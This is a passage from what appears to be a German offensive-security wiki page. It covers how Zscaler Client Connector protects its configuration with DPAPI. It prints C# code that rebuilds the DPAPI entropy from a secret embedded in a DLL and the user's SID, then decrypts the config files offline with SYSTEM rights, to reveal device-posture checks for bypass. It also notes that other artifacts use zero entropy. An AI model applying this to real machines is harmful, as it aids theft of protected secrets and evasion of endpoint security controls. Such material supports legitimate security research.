2. Die **SID** des Windows-Kontos, zu dem die Konfiguration gehört.

Der von der DLL implementierte Algorithmus entspricht:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Da das Geheimnis in eine DLL eingebettet ist, die von der Festplatte gelesen werden kann, **kann jeder lokale Angreifer mit SYSTEM-Rechten die Entropie für jede SID neu erzeugen** und die Blobs offline entschlüsseln:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Die Entschlüsselung liefert die vollständige JSON-Konfiguration, einschließlich jeder **Prüfung der Gerätesicherheitslage** und des jeweils erwarteten Werts – Informationen, die bei Versuchen, clientseitige Umgehungen zu entwickeln, sehr wertvoll sind.

> TIPP: Die anderen verschlüsselten Artefakte (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) sind mit DPAPI **ohne** Entropie (`16` Nullbytes) geschützt. Sie können daher direkt mit `ProtectedData.Unprotect` entschlüsselt werden, sobald SYSTEM-Rechte erlangt wurden.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Synacktiv – Sollten Sie Ihrem Zero Trust vertrauen? Umgehung von Zscaler-Prüfungen der Gerätesicherheitslage](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI-Geheimnisse. Sicherheitsanalyse und Datenwiederherstellung in DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [DPAPI-verschlüsselte Geheimnisse mit Mimikatz und C++ auslesen](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 – Windows DPAPI (Data Protection Application Programming Interface): Spoofing-Schwachstelle](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Die Sicherheit von Chrome-Cookies unter Windows verbessern](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: Einfache Extraktion optionaler DPAPI-Entropie](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Versionshinweise zu hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub-Repository](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI-Projektseite](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: Missbrauch von AD-ACLs, Knacken von KeePassXC-Argon2 und DPAPI-Entschlüsselung bis zum DC-Administrator](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – Verwendung und Optionen](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI in freier Wildbahn: Der Einsatz von KI bei realen Angriffen auf Organisationen](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn – Verschlüsselte Berichtserverdaten speichern](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn – Konfigurationsdatei RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
